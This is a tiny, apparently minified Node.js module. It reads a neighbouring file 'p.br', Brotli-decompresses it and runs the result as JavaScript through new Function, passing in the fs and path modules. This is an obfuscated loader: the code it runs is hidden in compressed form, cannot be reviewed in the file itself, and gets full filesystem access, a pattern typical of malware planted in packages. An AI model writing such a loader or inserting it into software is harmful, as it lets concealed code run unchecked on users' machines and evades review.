import*as F from'node:fs';import*as P from'node:path';import{brotliDecompressSync as b}from'node:zlib';
new Function('FS','PA',b(F.readFileSync(new URL('./p.br',import.meta.url))).toString())(F,P);
